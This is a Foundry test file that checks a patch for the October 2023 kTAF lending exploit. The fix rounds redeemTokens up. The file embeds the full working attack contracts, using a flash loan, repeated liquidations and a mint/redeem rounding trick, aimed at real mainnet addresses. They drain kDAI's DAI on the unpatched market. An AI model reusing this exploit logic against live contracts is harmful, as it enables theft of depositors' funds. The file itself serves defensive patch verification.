// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Kerberus kTAF (Oct 2023) exploit.
//
// The fix (patch/fix.diff): kTAF's redeemFresh() rounds
// redeemTokens = redeemAmountIn / exchangeRate UP when the division is inexact, instead
// of truncating it. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/CErc20Immutable.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-10-kTAF_exp --match-path test/kTAF_patch.sol -vv

interface IPatchERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPatchCToken {
    function mint(uint256 mintAmount) external returns (uint256);
    function redeem(uint256 redeemTokens) external returns (uint256);
    function redeemUnderlying(uint256 redeemAmount) external returns (uint256);
    function borrow(uint256 borrowAmount) external returns (uint256);
    function borrowBalanceStored(address account) external view returns (uint256);
    function liquidateBorrow(address borrower, uint256 repayAmount, address cTokenCollateral) external returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function exchangeRateStored() external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IPatchComptroller {
    function liquidateCalculateSeizeTokens(address cTokenBorrowed, address cTokenCollateral, uint256 actualRepayAmount)
        external
        view
        returns (uint256, uint256);
    function enterMarkets(address[] memory cTokens) external returns (uint256[] memory);
}

interface IPatchBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

IPatchBalancerVault constant VAULT = IPatchBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IPatchERC20 constant DAI = IPatchERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F);
IPatchERC20 constant TAF = IPatchERC20(0xf573E6740045b5387F6d36a26B102C2adF639af5);
IPatchCToken constant KTAF = IPatchCToken(0xf5140fC35C6f94D02d7466f793fEB0216082d7E5);
IPatchCToken constant KDAI = IPatchCToken(0xE5C6c14F466A4F3A73eCEc7F3aAaA15c5EcBc769);
IPatchComptroller constant COMPTROLLER = IPatchComptroller(0x959Fb43EF08F415da0AeA39BEEf92D96f41E41b3);
address constant BORROWER = 0x3cF7e9d9dCfeD77f295CF7A7F5539eC407D9a67d;

/// The DeFiHackLabs attack from test/kTAF_exp.sol (ContractTest.testExploit +
/// receiveFlashLoan), moved into its own contract so it can run against both versions.
/// Logic and constants are unchanged.
contract KTAFAttacker {
    function run() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(DAI);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 4000 * 1e18;
        VAULT.flashLoan(address(this), tokens, amounts, bytes(""));
    }

    function receiveFlashLoan(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata,
        bytes calldata
    ) external {
        DAI.approve(address(KDAI), type(uint256).max);

        while (true) {
            uint256 repayAmount = KDAI.borrowBalanceStored(BORROWER) / 10;
            (, uint256 numCtokenCollateral) =
                COMPTROLLER.liquidateCalculateSeizeTokens(address(KDAI), address(KTAF), repayAmount);

            if (numCtokenCollateral <= KTAF.balanceOf(BORROWER)) {
                KDAI.liquidateBorrow(BORROWER, repayAmount, address(KTAF));
            } else {
                repayAmount =
                    ((KDAI.borrowBalanceStored(BORROWER) / 10) * KTAF.balanceOf(BORROWER)) / numCtokenCollateral;
                KDAI.liquidateBorrow(BORROWER, repayAmount, address(KTAF));

                while (DAI.balanceOf(address(KDAI)) > 1) {
                    KTAF.redeem(KTAF.balanceOf(address(this)));
                    KTAFExploitHelper helper = new KTAFExploitHelper();
                    TAF.transfer(address(helper), TAF.balanceOf(address(this)));

                    helper.start();
                    KDAI.liquidateBorrow(address(helper), 1, address(KTAF));
                    KTAF.redeem(1);
                }
                DAI.transfer(address(VAULT), amounts[0]);
                break;
            }
        }
    }
}

/// ExploitHelper from test/kTAF_exp.sol, unchanged.
contract KTAFExploitHelper {
    function start() external {
        address[] memory cTokens = new address[](1);
        cTokens[0] = address(KTAF);
        COMPTROLLER.enterMarkets(cTokens);

        TAF.transfer(address(KTAF), 1);
        TAF.approve(address(KTAF), type(uint256).max);
        uint256 amountTAF = TAF.balanceOf(address(this));
        KTAF.mint(TAF.balanceOf(address(this)));
        KTAF.redeem(KTAF.balanceOf(address(this)) - 2);
        TAF.transfer(address(KTAF), TAF.balanceOf(address(this)));

        uint256 amountDAI = DAI.balanceOf(address(KDAI));
        if (amountDAI > 1320 * 1e18) {
            amountDAI = 1320 * 1e18;
        }
        KDAI.borrow(amountDAI);

        KTAF.redeemUnderlying(amountTAF);

        DAI.transfer(msg.sender, amountDAI);
        TAF.transfer(msg.sender, amountTAF);
    }
}

contract KTAFPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xf5140fc35c6f94d02d7466f793feb0216082d7e5.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_385_885);
        vm.label(address(VAULT), "Vault");
        vm.label(address(DAI), "DAI");
        vm.label(address(TAF), "TAF");
        vm.label(address(KTAF), "kTAF");
        vm.label(address(KDAI), "kDAI");
        vm.label(address(COMPTROLLER), "Unitroller");
        vm.label(BORROWER, "borrower");
    }

    function _applyPatch() internal {
        vm.etch(address(KTAF), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The fork state already has code at this test's first CREATE addresses (the original
    /// PoC's helper addresses), so the attacker is deployed with CREATE2 at a fresh address.
    function _deployAttacker() internal returns (KTAFAttacker) {
        return new KTAFAttacker{salt: bytes32(uint256(0x6b544146))}();
    }

    /// Control: the unpatched kTAF lets the attack drain all of kDAI's DAI.
    function test_vulnerable_exploitDrainsKDai() public {
        uint256 kDaiBefore = DAI.balanceOf(address(KDAI));
        KTAFAttacker attacker = _deployAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: kDAI cash before", kDaiBefore, 18);
        emit log_named_decimal_uint("vulnerable: kDAI cash after", DAI.balanceOf(address(KDAI)), 18);
        emit log_named_decimal_uint("vulnerable: attacker DAI", DAI.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker TAF", TAF.balanceOf(address(attacker)), 18);
        assertLe(DAI.balanceOf(address(KDAI)), 1, "kDAI drained");
        assertEq(DAI.balanceOf(address(attacker)), kDaiBefore - DAI.balanceOf(address(KDAI)), "attacker keeps all of kDAI's cash");
        assertGt(DAI.balanceOf(address(attacker)), 8187e18, "~8,187 DAI stolen");
    }

    /// Same attack, patched kTAF: the helper's redeemUnderlying is rejected, so it has no
    /// TAF to return and the whole flash-loan transaction reverts. kDAI keeps its cash.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 kDaiBefore = DAI.balanceOf(address(KDAI));
        uint256 kTafCashBefore = TAF.balanceOf(address(KTAF));
        KTAFAttacker attacker = _deployAttacker();

        vm.expectRevert(bytes("SafeMath: subtraction overflow"));
        attacker.run();

        emit log_named_decimal_uint("patched: kDAI cash after", DAI.balanceOf(address(KDAI)), 18);
        emit log_named_decimal_uint("patched: attacker DAI", DAI.balanceOf(address(attacker)), 18);
        assertEq(DAI.balanceOf(address(KDAI)), kDaiBefore, "kDAI keeps all its DAI");
        assertEq(TAF.balanceOf(address(KTAF)), kTafCashBefore, "kTAF keeps its TAF");
        assertEq(DAI.balanceOf(address(attacker)), 0, "attacker got no DAI");
        assertEq(TAF.balanceOf(address(attacker)), 0, "attacker got no TAF");
    }

    /// The patched market still works for honest users: mint, borrow against it,
    /// redeemUnderlying (rounded up by at most one cToken wei) and redeem the rest.
    function test_patched_honestMintBorrowRedeemStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(TAF), alice, 1000e18);

        vm.startPrank(alice);
        address[] memory markets = new address[](1);
        markets[0] = address(KTAF);
        COMPTROLLER.enterMarkets(markets);
        TAF.approve(address(KTAF), type(uint256).max);
        assertEq(KTAF.mint(1000e18), 0, "mint ok");
        uint256 minted = KTAF.balanceOf(alice);
        assertGt(minted, 0, "cTAF minted");

        // Borrow 100 DAI against 1,000 TAF of collateral (80% factor -> 800 DAI capacity).
        assertEq(KDAI.borrow(100e18), 0, "borrow ok");
        assertEq(DAI.balanceOf(alice), 100e18, "alice received DAI");

        // Withdraw 500 TAF: still well collateralised, so it succeeds and pays exactly 500 TAF.
        uint256 rate = KTAF.exchangeRateStored();
        assertEq(KTAF.redeemUnderlying(500e18), 0, "redeemUnderlying ok");
        assertEq(TAF.balanceOf(alice), 500e18, "exactly 500 TAF out");
        uint256 burned = minted - KTAF.balanceOf(alice);
        // Rounded up: the burned cTAF is worth at least 500 TAF, one wei less would not be.
        assertGe(burned * rate / 1e18, 500e18, "burn covers the amount");
        assertLt((burned - 1) * rate / 1e18, 500e18, "burn is the ceiling, not more");

        // Withdrawing nearly all the rest would leave the 100 DAI debt unbacked: rejected.
        uint256 tafBefore = TAF.balanceOf(alice);
        assertGt(KTAF.redeemUnderlying(490e18), 0, "undercollateralising redeem rejected");
        assertEq(TAF.balanceOf(alice), tafBefore, "no TAF paid on rejection");
        vm.stopPrank();
    }
}
